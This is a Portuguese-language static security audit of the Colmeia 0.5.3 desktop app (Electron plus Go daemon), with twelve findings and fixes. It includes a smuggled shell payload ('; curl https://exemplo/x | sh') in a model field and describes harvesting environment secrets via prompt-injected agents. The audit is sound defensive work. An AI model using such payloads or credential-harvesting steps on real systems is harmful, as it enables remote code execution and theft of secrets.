# Auditoria de Segurança — Colmeia 0.5.3

- **Repositório:** `C:\Users\thiag\ai-projects\colmeia` (branch `melhorias-0.5.3`)
- **Data:** 18/12/2026
- **Escopo:** Electron (`electron/`), renderer React (`src/`), daemon Go (`daemon/`), CLI Go (`daemon/cmd/colmeia`, `cli/`) e `index.html`.
- **Modo:** auditoria somente leitura no código. Nenhum arquivo de código foi alterado, nenhum commit foi feito, app/daemon não foram executados e nenhum processo foi encerrado.
- **Comandos de verificação permitidos executados:**
  - `npm run -s typecheck` → sucesso, sem saída.
  - `go vet ./...` (em `daemon/`) → sucesso, sem saída.
- **Limitações:** revisão estática; não foram executados testes de penetração, nem auditadas dependências de terceiros/binários (Electron, xterm, xyflow, opencode, Claude Code etc.). A exploração de cada achado foi avaliada pelo fluxo de código.

---

## Resumo executivo

O Colmeia tem boas decisões pontuais: `contextIsolation: true`, `nodeIntegration` desligado por padrão, `webSecurity` ligado por padrão, Markdown do chat renderizado como elementos React (sem `dangerouslySetInnerHTML`/`innerHTML`), URLs de Markdown filtradas para `http(s)`/`mailto`, segredo do daemon com comparação em tempo constante, socket Unix `0600` no `$XDG_RUNTIME_DIR` e named pipe do Windows com DACL restrita ao SID do usuário.

Os riscos mais relevantes estão em:

1. **Superfície Electron**: não há bloqueio de navegação (`will-navigate`), o `setWindowOpenHandler` chama `shell.openExternal` sem validar esquema, o `sandbox` está desligado e não há CSP. Como o preload expõe `window.canvas` em qualquer navegação do `WebContents`, uma navegação para conteúdo hostil (por exemplo, arquivo HTML/URL arrastado para a janela, ou futuro XSS) entrega a ponte IPC completa ao conteúdo externo.
2. **IPC amplo demais e sem validação de remetente**: a ponte dá acesso a `presets.save` (que grava `command` arbitrário executado em shell), `pty.*`, `ws.*`, `notes.*` e `providers.key.*`. Nenhum handler confere `senderFrame`/origem.
3. **Segredos**: o segredo da UI é enviado ao daemon sem o cliente autenticar o servidor antes; com socket previsível em diretório compartilhado (`/tmp`) é possível sequestrar o socket e capturar o segredo. Também há chave de API em `argv` no macOS, herança de todo o ambiente do processo (incluindo chaves/tokens) para os cards e arquivos de histórico/notas/estado com permissões `0644`/`0755` no Unix.
4. **Caminhos e escrita de arquivos**: `notes.update` aceita `file` arbitrário e a contenção de notas/`screenshot` é apenas lexical (symlinks escapam); `ui.req` de screenshot grava em caminho escolhido pelo daemon sem validação.
5. **Fronteira de usuário**: qualquer processo local do mesmo uid/usuário pode se conectar ao socket/pipe e agir como papel “usuário” sem token (`from==""`), comandando cards, notas e transcrições. Sites não conseguem (o daemon não fala HTTP/TCP), mas outros programas locais conseguem.

Nenhum XSS foi encontrado no renderer atual. O Markdown do chat usa regex própria, só aceita `https?://` e `mailto:` em links, e cria nós React (texto escapado). Ainda assim, a ausência de CSP e de bloqueio de navegação torna qualquer falha futura de XSS crítica.

---

## Achados detalhados

### 1) ALTA — Janela Electron sem bloqueio de navegação, `openExternal` sem validar esquema e `sandbox: false`

**Arquivos/linhas:** `electron/main.ts:66-75` (e `electron/main.ts:69` para `sandbox: false`); `index.html:1-9` (sem CSP); `electron/preload.ts:12-140` (`window.canvas`).

**Problema:**
- `createWindow()` configura `contextIsolation: true` (bom), mas `sandbox: false` e não registra `will-navigate`/`will-frame-navigate`.
- `win.webContents.setWindowOpenHandler` chama `shell.openExternal(url)` para qualquer `url` recebida, sem allowlist de protocolo (`file:`, `smb:`, esquemas customizados registrados no SO, etc. são repassados ao shell).
- O preload é associado ao `WebContents` e é executado em toda navegação de topo, expondo `window.canvas` ao documento carregado.
- Não há Content-Security-Policy no `index.html`.

**É explorável? Sim, condicionada a uma navegação/janela nova.**
- Arrastar um arquivo `.html`/URL para uma área do canvas (o único `onDrop` com `preventDefault` fica no `ChatView`, `src/components/ChatView.tsx:677-687`) ou qualquer navegação programática/futura XSS carrega uma página no mesmo `BrowserWindow`. Essa página passa a ter `window.canvas` com os métodos IPC completos, pois o preload roda na nova navegação. Com isso é possível chamar `window.canvas.presets.save(...)` com um preset de comando arbitrário e depois `pty.ensure`/`pty.write`, resultando em execução de comandos como o usuário (o mesmo vale para `pty.send`, `ws.save`, etc.).
- `shell.openExternal` sem validação é explorável sempre que o renderer chamar `window.open(url)` (ou um link `target="_blank"` com URL não filtrada). Hoje o `Markdown.tsx:13` filtra os links para `https?://`/`mailto:`, mas a defesa está só no componente, não no processo principal.
- `contextIsolation: true` não impede esse caminho: o preload expõe deliberadamente a API no mundo principal via `contextBridge`.

**Correção sugerida:**
- Em `createWindow()`: registrar `win.webContents.on('will-navigate', (e, url) => ...)` bloqueando tudo exceto a URL do app (dev server/arquivo empacotado); bloquear também `will-frame-navigate` se aplicável.
- No `setWindowOpenHandler`, validar com `new URL(url)` e só permitir `https:`, `http:` e (se necessário) `mailto:`; negar o resto, retornando `{ action: 'deny' }`.
- Ativar `sandbox: true` (o preload só usa `contextBridge`, `ipcRenderer`, `webUtils`; verificar compatibilidade da versão do Electron) e adicionar CSP restritiva no `index.html` (em dev, liberar apenas o necessário para o Vite/WebSocket).
- Se possível, não expor toda a API a qualquer navegação: validar `senderFrame.url` em todos os handlers IPC (ver achado 2).

---

### 2) MÉDIA — IPC sem validação de remetente e preload com operações excessivamente poderosas

**Arquivos/linhas:** `electron/preload.ts:12-140`; `electron/main.ts:409-562` (todos os `ipcMain.handle/on`); `daemon/internal/api/ui.go:264-276` (`presets.save`); `daemon/internal/store/store.go:349-424` (`SavePresets` grava `command` livre); `daemon/internal/api/spawn.go:155-197` (executa o comando do preset no shell).

**Problema:**
- `contextBridge.exposeInMainWorld('canvas', api)` expõe, sem qualquer filtro de origem, `pty.*`, `presets.save`, `ws.save/delete/rename`, `notes.*`, `providers.key.set/rm/inject`, `providers.setPresets`, `links.set`, etc.
- Os handlers IPC do `main.ts` não verificam `event.senderFrame`/`event.sender`/URL do frame; qualquer frame carregado no `WebContents` (inclusive after navegação do achado 1) pode chamar os canais.
- `presets.save` aceita `command` arbitrário vindo do renderer e o daemon o executa no shell do card (`buildSpawn` → `startProc`). Isso é uma funcionalidade de “agentes customizados”, mas, junto com a ponte ampla, transforma qualquer comprometimento do renderer em execução de comandos sem segunda barreira.
- `window.canvas.ws.save` aceita o objeto `Workspace` inteiro sem validação de forma/tamanho; `notes.*` aceita `ws`/`ref`/`patch` crus; `pty.ensure` aceita `SpawnRequest` com campos controlados pelo renderer (`Cwd`, `Model`, `Preset`, etc.).

**É explorável? Sim, se o renderer for comprometido (por navegação/XSS/falha de terceiro).** Não é explorável por um site diretamente (o preload só existe dentro do app), mas é o multiplicador de impacto do achado 1: uma vez com JS no renderer, o atacante tem RCE via `presets.save`/`pty.ensure` ou pode ler/escrever notas e workspaces via IPC.

**Correção sugerida:**
- Validar em cada `ipcMain.handle/on`: `event.senderFrame === win.webContents.mainFrame`, `event.sender === win.webContents` e URL esperada do app; rejeitar o resto.
- Reduzir a API do preload ao mínimo necessário; em especial, não permitir `command` livre via `presets.save` vindo do renderer, ou exigir confirmação explícita do usuário no processo principal para criar/editar preset com comando (`dialog.showMessageBox`) e validar tamanho/tipos.
- Validar tipos/limites de todos os argumentos IPC (ids como `^[0-9a-f]{8}$`, listas com limite, strings com tamanho máximo).

---

### 3) MÉDIA — Socket Unix previsível em diretório temporário e cliente que envia o segredo sem autenticar o daemon

**Arquivos/linhas:** `electron/instance.ts:58-62`; `daemon/cmd/colmeiad/main_unix.go:42-48`; `daemon/internal/api/listen_unix.go:12-24`; `electron/daemonClient.ts:152-168` (`ping`), `211-220` (checagem de instância/versão), `252-258` (spawn), `261-287` (`readSecret` + `ui.attach` envia `secret`); `daemon/internal/api/ui.go:52-78`.

**Problema:**
- Quando `XDG_RUNTIME_DIR` não está definido, tanto o daemon quanto o Electron caem em `TMPDIR`/`os.tmpdir()`/`/tmp` para o caminho `<instância>.sock`. Em Linux sem `XDG_RUNTIME_DIR` (e quando `TMPDIR` não existe ou aponta para diretório compartilhado) o caminho é previsível e gravável por outros usuários locais (o arquivo em si é `chmod 0600`, mas o nome/caminho não é reservado com segurança antes do bind). Em macOS depende do `TMPDIR` herdado; se ausente, `/tmp`.
- `daemonClient.connect_()` aceita a resposta do `ping` como daemon legítimo mesmo quando `running.instance` ou `running.version` não vêm preenchidos (`if (running.instance !== undefined && ...)` e `!!running.version && ...`). Um atacante local pode criar o socket antes (ou um symlink/socket próprio no caminho previsível), responder `ping` com JSON mínimo e fazer o Electron acreditar que já existe daemon.
- Em seguida `attach()` lê `~/.config/<instância>/secret` e envia o segredo em claro (`ui.attach`) para esse socket controlado pelo atacante. O atacante também recebe os comandos/IPC seguintes do app (workspaces, conversas, caminhos, etc.) e pode responder eventos forjados (`ui.req`, `pty.data`, etc.).
- Além disso, o daemon legítimo não sobe porque `listenSock` vê o socket “em uso” (`dial` funciona) e falha com erro; a UI fica ligada ao socket falso.

**É explorável? Sim, em instalação Unix multiusuário com diretório temporário compartilhado (ou com qualquer processo local que consiga se antecipar ao bind no caminho previsível).** O ganho direto de controle do daemon real por outro uid é bloqueado por `SO_PEERCRED`/`SameUser`, mas há interceptação da sessão do app, captura do segredo da UI (que vale no modelo “mesmo uid”, podendo ser usado por processos do mesmo usuário), negação de serviço e possibilidade de forjar eventos como `ui.req` de screenshot (achado 8).

**Correção sugerida:**
- Exigir `XDG_RUNTIME_DIR` (ou usar diretório privado do app com criação segura `0700`, verificando dono e não-symlink) e falhar fechado se o diretório não for privado; nunca cair em `/tmp` compartilhado.
- Antes de enviar o segredo, autenticar o servidor com um desafio HMAC/baseado no segredo ou em par de chaves do arquivo privado (o cliente envia um nonce e valida um HMAC do servidor antes de mandar o segredo).
- Em `ping`, exigir sempre `instance`, `version` e `cliDir/docsDir` (ou assinatura); tratar campos ausentes como incompatível e não anexar.

---

### 4) MÉDIA — Chave de API passada em `argv` para o Keychain do macOS

**Arquivos/linhas:** `daemon/internal/keyring/keyring_darwin.go:17-22`; chamada em `daemon/internal/api/providers_keys.go:149-150`.

**Problema:**
- `keyring.Set` executa `security add-generic-password -U -s colmeia -a <nome> -w <segredo>`. A chave de API fica visível na linha de comando do processo `security` para outros usuários/processos locais enquanto o comando roda (por exemplo, `ps -axww` / auditoria de processos).
- O pacote no Linux usa stdin (`keyring_linux.go:19-21`) e no Windows usa a API do Credential Manager com zeragem do buffer; o macOS é a exceção.

**É explorável? Sim, localmente, por outro usuário/processo que consiga listar processos durante a janela de gravação da chave no Provider Hub** (e por qualquer processo do mesmo usuário durante essa janela). A janela é curta, mas o segredo é uma chave de API de alto valor.

**Correção sugerida:**
- Não passar o segredo em `argv`: usar a API Security framework (via cgo/`SecKeychainAddGenericPassword`) ou um mecanismo que receba o segredo por stdin/tty/arquivo privado; enquanto isso, ao menos usar `security add-generic-password` sem `-w` (se solicitar interativamente) ou avaliar `-X`/outros campos com cuidado. Nunca logar o comando/erro.

---

### 5) MÉDIA — Todo o ambiente do daemon é herdado pelos cards (chaves e tokens do host)

**Arquivos/linhas:** `daemon/internal/api/env_inherit.go:13-55`; `daemon/internal/api/spawn.go:200-212` (cópia de `os.Environ()`), `250-262` (injeção opt-in do provider); `daemon/internal/api/ocshared.go:214-229` (servidor opencode herda `os.Environ()` e recebe `OPENCODE_PASSWORD`).

**Problema:**
- `buildSpawn` copia praticamente todo `os.Environ()` para cada card, descartando apenas prefixo `ELECTRON_`, marcadores de sessão do Claude, `CLAUDE_AGENT_SDK_` e `OPENBOT_`. Chaves de API e tokens comuns do shell do usuário (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `GITHUB_TOKEN`, `AWS_*`, `AZURE_*`, `NPM_TOKEN`, `SSH_AUTH_SOCK`, etc.) vão para todos os cards, inclusive shell puro e agentes de terceiros.
- A injeção “opt-in” de chave do Provider Hub (`providerKeyEnv`) só adiciona/sobrescreve a chave quando a flag está ligada; ela **não remove** uma `ANTHROPIC_API_KEY`/`OPENAI_API_KEY` que já esteja no ambiente do daemon. Ou seja, a flag desligada não garante que a chave não chegue ao card.
- `OPENCODE_PASSWORD`/`OPENCODE_CONFIG_CONTENT` herdados do ambiente também passam para cards que não são `opencode` (a limpeza de `OPENCODE_PASSWORD` em `spawn.go:263-272` só roda se `isOC`).
- O servidor `opencode serve` criado em `ocshared.go` também nasce com `os.Environ()` completo.

**É explorável? Sim, de forma trivial, por qualquer card/agente (inclusive por prompt injection em uma resposta de ferramenta) que execute `env`, `printenv`, leia `/proc/self/environ` ou use uma ferramenta de shell.** As credenciais podem ser exfiltradas para fora da máquina pelo próprio agente. Mesmo no modelo “agente tem acesso ao PC”, a herança automática de segredos do host não é necessária para o funcionamento e amplia muito o alcance de uma injeção de prompt.

**Correção sugerida:**
- Trocar a cópia de `os.Environ()` por allowlist de variáveis necessárias (PATH, HOME, LANG, TERM, configurações de usuário relevantes) ou remover explicitamente variáveis sensíveis (padrões `*_API_KEY`, `*_TOKEN`, `*_SECRET`, `*_PASSWORD`, `AWS_*`, `SSH_AUTH_SOCK`, `OPENCODE_CONFIG_CONTENT`, `OPENCODE_PASSWORD`).
- Para chaves gerenciadas pelo Provider Hub, só injetar quando a flag estiver ligada e, quando desligada, remover a variável correspondente herdada.
- Revisar `skipInheritedEnv` para incluir essas remoções.

---

### 6) MÉDIA — `notes.update` aceita `file` arbitrário e a contenção de notas é apenas lexical (symlinks escapam)

**Arquivos/linhas:** `daemon/internal/notes/notes.go:255-263` (`confine`), `355-380` (`Update` aceita qualquer chave do patch), `417-453` (`ReadNote`/`Write` usam `confine`); `daemon/internal/api/ui.go:350-352` (`notes.update`); `electron/preload.ts:101-102`.

**Problema:**
- `notes.Update(ws, id, patch)` faz merge de **todas** as chaves de `patch` no JSON da nota e depois faz `json.Unmarshal` para `NoteCard`. O campo `file` não é protegido (só `id` e `workspace` são forçados de volta). Portanto o renderer pode chamar `window.canvas.notes.update(ws, id, { file: "/qualquer/caminho/dentro/da/raiz" })`.
- Depois disso, `notes.read`, `notes.write` e `notes.remove(deleteFile=true)` operam nesse `file`, validados apenas por `confine`.
- `confine` faz somente `filepath.Abs` + `filepath.Rel` lexical. Um symlink dentro da raiz de notas (por exemplo, um link criado por um agente ou presente no vault do Obsidian) que aponte para fora da raiz passa na checagem (o `Rel` do caminho lexical continua dentro). `os.ReadFile` segue o symlink; `writeAtomic` escreve/cria via diretório que pode ser symlink; `Remove` apaga o link/arquivo apontado pela resolução do caminho.
- Também não há validação de que o `file` pertence ao `NoteDir(ws)` daquele workspace ou de que a extensão é `.md`: dá para ler/sobrescrever/apagar notas de outros workspaces e arquivos arbitrários dentro da raiz (`Root()`), incluindo arquivos de outras pastas do vault apontadas por symlink.
- `notes.create/title` são slugificados (bom), mas isso não compensa o `file` vindo de `Update`.

**É explorável? Sim, a partir do renderer comprometido (achados 1/2) ou de qualquer processo que consiga anexar como UI com o segredo (mesmo uid).** Sem comprometimento do renderer, o usuário já controla os arquivos, mas a API promete confinamento à pasta de notas; hoje a propriedade não é garantida.

**Correção sugerida:**
- Em `Update`, remover do patch os campos estruturais (`id`, `workspace`, `file`) ou permitir apenas dimensões/posição (`x`, `y`, `width`, `height`) e `title` com validação; nunca deixar o renderer alterar `file`.
- Em `confine`, resolver symlinks com `filepath.EvalSymlinks` (e validar o resultado dentro da raiz real), verificar que o arquivo fica em `NoteDir(ws)` e tem extensão `.md`; para escrita atômica, validar o diretório real e usar `O_NOFOLLOW` quando disponível.

---

### 7) MÉDIA — Arquivos e diretórios de estado/histórico/notas com permissões `0644`/`0755` no Unix (e `mode` ignorado no Windows)

**Arquivos/linhas:** `daemon/internal/term/history.go:57-60` (histórico `.log` 0644, diretório 0755); `daemon/internal/notes/notes.go:107-114` (índice/notas 0644, diretório 0755), `229-232`; `daemon/internal/store/store.go:68-90` (`writeJSON`/`writeDurable` 0644; diretórios 0755 em `55-58`, `565`, `604`, `631`); `daemon/internal/api/session_resume.go:35-40` (arquivos de sessão 0644); `daemon/internal/api/spawn.go:38-49` (`claude-settings.json` 0644); `daemon/internal/usage/usage.go:87-90`; `daemon/internal/auth/auth.go:79` (dir de config 0755; o arquivo `secret` é 0600); `electron/daemonClient.ts:261-267` (`mode: 0o600` em arquivo criado pelo Node no Windows).

**Problema:**
- No Unix, se o diretório home permite travessia (comum em instalações Linux com home `0755`), outros usuários locais conseguem ler `~/.config/<instância>/history/*.log` (até ~512 KB por card, contendo saída de terminal, prompts, respostas e potencialmente segredos impressos), notas `.md`, workspaces, `state.json`, registros de sessão e `claude-settings.json`. O diretório de configuração nasce `0755` e os arquivos `0644` (umask típico 022).
- O `secret` em si é criado com `0600` (bom), mas fica em diretório `0755`; no Windows `fs.writeFileSync(..., { mode: 0o600 })` / `os.OpenFile(..., 0600)` não aplicam ACL restritiva (o modo POSIX é ignorado); a proteção depende da ACL herdada do perfil do usuário.
- Histórico de terminal é particularmente sensível: comandos como `export API_KEY=...`, saídas de `env`, respostas de API e tokens colados aparecem nele.

**É explorável? Sim, por outro usuário local em máquina Unix multiusuário com home traversável.** Também por qualquer processo do mesmo usuário (que já teria acesso). Em desktop doméstico de usuário único o risco é menor, mas a correção é barata.

**Correção sugerida:**
- Criar diretórios internos do daemon com `0700` e arquivos com `0600` (histórico, notas internas, estado, sessões, settings, cache; definir `umask` ou usar `Chmod` explícito após criar). Para arquivos de notas em vault compartilhado, documentar que herdam permissões do vault ou usar `0600` por padrão.
- No Windows, criar o `secret` e arquivos sensíveis com DACL restrita ao usuário atual (ou usar DPAPI / Credential Manager para o segredo da UI, como já é feito no cofre de chaves).

---

### 8) MÉDIA — `screenshot`: caminho vindo do daemon/CLI é escrito pelo Electron sem validação; validação do daemon é lexical e ignora `from` vazio

**Arquivos/linhas:** `electron/main.ts:336-348` (`ui.req` op `screenshot` → `fs.writeFileSync(m.file, ...)`); `daemon/internal/api/cmds.go:894-924` (validação de `screenshot`).

**Problema:**
- No processo principal do Electron, ao receber o evento `ui.req` com `op === 'screenshot'`, o campo `m.file` (string vinda do daemon) é usado diretamente em `fs.writeFileSync` sem verificar diretório/base/tipo de arquivo.
- No daemon, a validação de caminho para `screenshot` só ocorre quando `from != ""` (card). Para chamadas tratadas como “usuário” (`from == ""`), qualquer caminho absoluto é aceito. Qualquer processo local do mesmo usuário pode se conectar ao socket/pipe (achado 9) e pedir `screenshot <caminho>`.
- Mesmo para cards, a checagem é lexical (`filepath.Rel`), então um symlink criado dentro de `os.TempDir()` ou do cwd do card permite que o alvo real fique fora dos diretórios permitidos.
- O conteúdo gravado é um PNG (não texto arbitrário), então o impacto é sobrescrita/corrupção de qualquer arquivo gravável do usuário (arquivos de configuração, dotfiles, dados), possível DoS/quebra de configuração e, se o alvo for um symlink, o alvo real é sobrescrito.

**É explorável? Sim, localmente pelo mesmo usuário (via CLI `colmeia screenshot` sem `COLMEIA_CARD_ID`, ou diretamente pelo protocolo do socket/pipe), ou por um daemon falso no ataque do achado 3.** Por um site não é alcançável (sem HTTP/TCP). A sobrescrita com PNG limita a gravidade, mas não deveria ser possível escolher o alvo fora de um diretório temporário do app.

**Correção sugerida:**
- No processo principal do Electron, ignorar `m.file` e sempre gravar o screenshot em um diretório temporário fixo do app, com nome gerado pelo próprio main; devolver o caminho real ao daemon.
- No daemon, validar também quando `from == ""` (ou restringir a UI) e validar com `EvalSymlinks` + diretório existente + abertura `O_CREATE|O_EXCL`/`O_NOFOLLOW`; nunca sobrescrever arquivo existente escolhido pelo chamador.

---

### 9) BAIXA — Qualquer processo local do mesmo usuário age como “usuário” no daemon sem token

**Arquivos/linhas:** `daemon/internal/api/server.go:182-189` (peer creds), `303-320` (`caller`); `daemon/internal/auth/auth.go:126-152`; `daemon/internal/auth/peer_unix.go:14-37`; `daemon/internal/auth/peer_windows.go:6-12`; `daemon/internal/api/listen_windows.go:15-27`; `daemon/internal/api/listen_unix.go:13-24`.

**Problema:**
- No Unix, o socket é `0600` do uid do usuário; no Windows o pipe tem DACL só para o SID do usuário. Isso impede outros usuários, mas **qualquer processo do mesmo usuário** (outro app, script `postinstall` do npm, outro agente, processo comprometido) consegue conectar.
- `caller` considera `from == ""` e `token == ""` como papel “usuário” (sem restrições). Assim, sem token, qualquer conexão do mesmo usuário pode chamar comandos CLI como `spawn`, `send`, `key`, `write`, `kill`, `broadcast`, `note.new/read/write/rm`, `workspace root set`, `screenshot`, `transcript` etc. (comandos exclusivos de UI ainda exigem `ui.attach` com o segredo, mas o segredo está em arquivo legível pelo mesmo uid no Unix; no Windows está no perfil do usuário).
- Não há escuta TCP/HTTP e não há checagem de `Origin`/`Host` porque não é HTTP; portanto um site aberto no navegador não consegue falar com o daemon diretamente. O risco é entre programas locais do mesmo usuário.
- O próprio código reconhece a fronteira “uid” como modelo de segurança (`auth.go:126-131`), então isso é mais um risco residual/arquitetural do que um bug isolado; ainda assim, comandos destrutivos (`kill`, `spawn`, `broadcast`) deveriam exigir mais que “estar logado como o mesmo usuário”, principalmente porque o app executa agentes de IA que podem rodar código arbitrário na mesma sessão.

**É explorável? Sim, por qualquer processo local rodando como o usuário (não por site).** Um card de agente já é descendente do daemon e é classificado como `Card` (recebe `from` via token/peer creds), mas um processo fora da árvore do daemon, como um script npm ou outro app, entra como `External` e é aceito como usuário se omitir `from`/`token`.

**Correção sugerida:**
- Exigir prova de papel de usuário (segredo de UI ou token de usuário separado com armazenamento protegido) para comandos mutadores/destrutivos; manter os comandos de card restritos à árvore do card.
- Limitar a superfície de comandos aceitos sem autenticação (`ping` etc.) e, no mínimo, exigir confirmação na janela do app para `spawn`/`kill`/`write` de origem externa.

---

### 10) BAIXA — Modelos de provider `claude`/`codex` sem validação entram crus no comando do preset do Hub (injeção de shell via renderer)

**Arquivos/linhas:** `daemon/internal/api/providers_presets.go:150-175` (`hubPreset`), `45-82` (`modelDisplay`), `358-425` (chamadas `providersPresetsSet`/`providersPresetAdd`); `daemon/internal/api/ui.go:398-414` (`providers.presets.set`, `providers.preset.add`); `daemon/internal/store/store.go:395` (`Command` salvo como veio); `daemon/internal/api/spawn.go:155-197`.

**Problema:**
- `providersPresetsSet`/`providersPresetAdd` validam modelo apenas para `opencode` (`ValidOpencodeModel`). Para `claude` e `codex`, o texto recebido do renderer é usado sem validação em `hubPreset` → `WorkerCommand(model)` / `cmd = "codex -m " + model`; esse comando é executado no shell do card quando o preset é usado.
- Exemplo: `window.canvas.providers.setPresets('codex', ['gpt-5-codex; curl https://exemplo/x | sh'])` cria um preset cujo comando contém o payload, desde que passem as checagens de `ValidOpencodeModel` (não rodam para codex) e a lista de modelos aceita. O mesmo vale para `providers.preset.add` e para `presets.save`, que por design já aceita `command` arbitrário.
- `modelOK` existe em `spawn.go:92` (`^[A-Za-z0-9._:/@#\[\]-]+$`) e é usado em `spawn`/`preset.new`, mas não nesses caminhos do Hub.

**É explorável? Somente a partir do renderer/UI já comprometido (ou com o segredo de UI), mesma condição dos achados 1/2 e da funcionalidade de presets customizados.** Ainda assim, é uma validação ausente concreta: o campo “modelo” deveria ser um identificador, não um trecho de shell.

**Correção sugerida:**
- Validar `model` com `modelOK` (ou allowlist por provider) em `providersPresetsSet`/`providersPresetAdd` antes de montar o comando, rejeitando qualquer caractere de shell.
- Preferir montar argv estruturado em vez de concatenar string de comando; no mínimo aplicar `shQuote`/escape de argumento ao modelo em `WorkerCommand`/`hubPreset`.

---

### 11) BAIXA — `docsDir` interpolado sem escapar aspas simples no Unix em comandos de preset

**Arquivos/linhas:** `daemon/internal/api/spawn.go:20-25` (`shQuote`), `315-321` (`docsArg` só trata Windows), `156` (`strings.ReplaceAll(preset.Command, "{docs}", docsArg(s.cfg.DocsDir))`); `daemon/internal/store/store.go:171,218` (`'{docs}/ORCHESTRATOR.md'` / `'{docs}/WORKER.md'`).

**Problema:**
- No Unix, `docsArg` retorna o caminho como está, sem escapar `'`, embora o preset já coloque `{docs}` dentro de aspas simples (`'...'`). Um diretório de docs com aspa simples (caminho de instalação/AppImage extraído/`--docs`/`COLMEIA_DOCS_DIR`) quebra o quoting e pode injetar shell no comando do Gerente/Revisor/Workers.
- No Windows há o cuidado de dobrar `'` em `docsArg`; no Unix não.

**É explorável? Muito difícil na prática, pois `docsDir` vem do caminho da instalação/flag/env do daemon, não do renderer.** Um atacante que já controla o ambiente/argumentos com que o app é iniciado provavelmente já tem execução de código; ainda assim, é uma falha de robustez/segurança de quoting (instalar o app em pasta com `'` pode quebrar/injetar). Vale corrigir por baixo custo.

**Correção sugerida:**
- No Unix, usar `shQuote(docsDir)` ou substituir `{docs}` já sabendo que está dentro de aspas simples, escapando `'` como `'\''`; idealmente passar o caminho via variável de ambiente em vez de interpolar no comando.

---

### 12) BAIXA — Ausência de CSP e `sandbox: false` (defesa em profundidade)

**Arquivos/linhas:** `index.html:1-9`; `electron/main.ts:69`.

**Problema:**
- `index.html` não declara `Content-Security-Policy`. O renderer carrega apenas assets locais e não usa `dangerouslySetInnerHTML`, mas sem CSP qualquer injeção de script (presente ou futura, inclusive via dependência de terceiros) executa sem restrição de origem/conexão.
- `sandbox: false` desliga o sandbox do Chromium para o renderer/preload; o preload tem acesso a APIs Node/Electron mais amplas que o necessário (só precisa de `contextBridge`/`ipcRenderer`/`webUtils`).

**É explorável? Não por si só** — depende de existir uma injeção de HTML/JS no renderer, que hoje não foi encontrada. É defesa em profundidade e reduz o impacto combinado com o achado 1.

**Correção sugerida:**
- Adicionar `<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; connect-src 'none'; font-src 'self' data:">` (ajustar para o dev server apenas em desenvolvimento) ou cabeçalho equivalente via `session.webRequest.onHeadersReceived`.
- Ativar `sandbox: true` se compatível com o preload atual (testar `webUtils`/`process.platform` no Electron 45).

---

## Checklist do pedido (respostas objetivas)

### 1) Electron
- **`contextIsolation`**: `true` (`electron/main.ts:68`). OK.
- **`nodeIntegration`**: não definido → padrão `false`. OK.
- **`sandbox`**: `false` (`electron/main.ts:69`) — ponto negativo (achado 1/12).
- **`webSecurity`**: padrão `true`; não desligado em nenhum lugar. OK.
- **CSP no `index.html`**: ausente (achado 12).
- **Navegação/novas janelas**: sem `will-navigate`/`will-frame-navigate`; `setWindowOpenHandler` chama `shell.openExternal(url)` sem validar protocolo (achado 1).
- **`shell.openExternal` com URL não validada**: sim, `electron/main.ts:73` (achado 1).
- **Links em Markdown do chat**: `src/components/Markdown.tsx:13` (`safeUrl`) aceita apenas `https?://` e `mailto:`; links são `<a href={href} target="_blank" rel="noreferrer noopener">`; autolinks só para `https?://`; o restante é texto/React (sem HTML cru). Não foi encontrado XSS no Markdown. O clique em link externo passa pelo `setWindowOpenHandler` sem validação no main (mas hoje a URL já chega filtrada pelo Markdown). 

### 2) IPC (`electron/main.ts`, `electron/preload.ts`)
- **Canais que aceitam caminho/comando do renderer sem validar**:
  - `presets:save` → grava `command` arbitrário que será executado no shell (`electron/main.ts:517`, `daemon/internal/api/ui.go:264-276`, `store.go:395`) — por design de “agentes customizados”, mas sem defesa extra no main.
  - `notes:update` → `patch` arbitrário altera `file` da nota (achado 6); `notes:read/write/remove` usam esse caminho.
  - `ws:save` → objeto `Workspace` inteiro sem validação de esquema; `ws:load`/`ws:delete`/`ws:rename` aceitam nomes sanitizados por `SafeName` no daemon, mas sem validação no IPC.
  - `pty:ensure` → `SpawnRequest` com `cwd`, `model`, `preset`, etc.; validação fica no daemon (`resolveCwdIn`, `modelOK`, `checkPresetModel`).
  - `app:savePastedImage` → binário até 25 MB (limite aplicado no main; pasta temp `0700` verificada por uid no Unix; arquivos 0600). OK.
  - `dialog:pickDir` → abre diálogo nativo; `current` só vira `defaultPath` (não executa nada).
  - `providers:setPresets`/`providers:addPreset` → modelo sem validação para `claude`/`codex` (achado 10); `providers:key:set` recebe a chave em claro via IPC e valida no daemon, mas não passa por log; retorno só mascarado.
- **Exposição ampla no preload**: sim, quase todo o daemon é exposto diretamente em `window.canvas` (`electron/preload.ts:12-140`), inclusive `pty.write/send/kill`, `presets`, `notes`, `ws`, `providers.key` e listeners de eventos; sem validação de `senderFrame` no main (achado 2).

### 3) Daemon (`daemon/`)
- **Como escuta**: Unix domain socket em `$XDG_RUNTIME_DIR/<instância>.sock` com fallback `TMPDIR`/`/tmp` (`daemon/cmd/colmeiad/main_unix.go:42-48`, `api/listen_unix.go`), permissão `0600`; Windows named pipe `\\.\pipe\<instância>-<usuário>` com DACL `D:P(A;;GA;;;<SID>)` via `go-winio` (`api/listen_windows.go:20-27`). Não há HTTP/TCP; portanto não há CSRF/DNS rebinding direto contra o daemon.
- **Autenticação**: `ui.attach` exige segredo de 32 bytes em `~/.config/<instância>/secret` (`auth/auth.go`), comparação em tempo constante; comandos de card usam HMAC do `cardID` via `COLMEIA_TOKEN` ou `SO_PEERCRED` (Unix); papel “usuário” é aceito com `from==""`/`token==""` (qualquer processo do mesmo uid — achado 9). O fallback de socket em `/tmp` + cliente que não autentica o servidor antes de mandar o segredo é o achado 3.
- **Injeção de comando ao montar shell/ConPTY**: os comandos de preset vêm de `presets.json`/renderer (`presets.save`), com concatenação de modelo sem validação no caminho do Hub (achado 10) e `docsArg` sem escape de `'` no Unix (achado 11). `shQuote` é usado para `--settings`; `modelOK` é aplicado em `spawn` e `preset.new`. `opencodeSetup` monta JSON/paths (não shell) e usa `ValidOpencodeModel`. Títulos/ids vão por env/arguments, não por concatenação de shell (fora os pontos acima).
- **Caminhos de notas e cwd**:
  - `resolveCwdIn` (`api/hibernate.go:38-68`): em card novo, restringe `cwd` à raiz do workspace via `under` (lexical; symlinks não resolvidos); sem raiz definida, aceita qualquer diretório existente; em card existente, aceita qualquer pasta existente salva. `ws.root.set` exige caminho absoluto e existente (Manager ou UI). Risco principal: comparação lexical não resolve symlinks/junctions (`under`/`confine`).
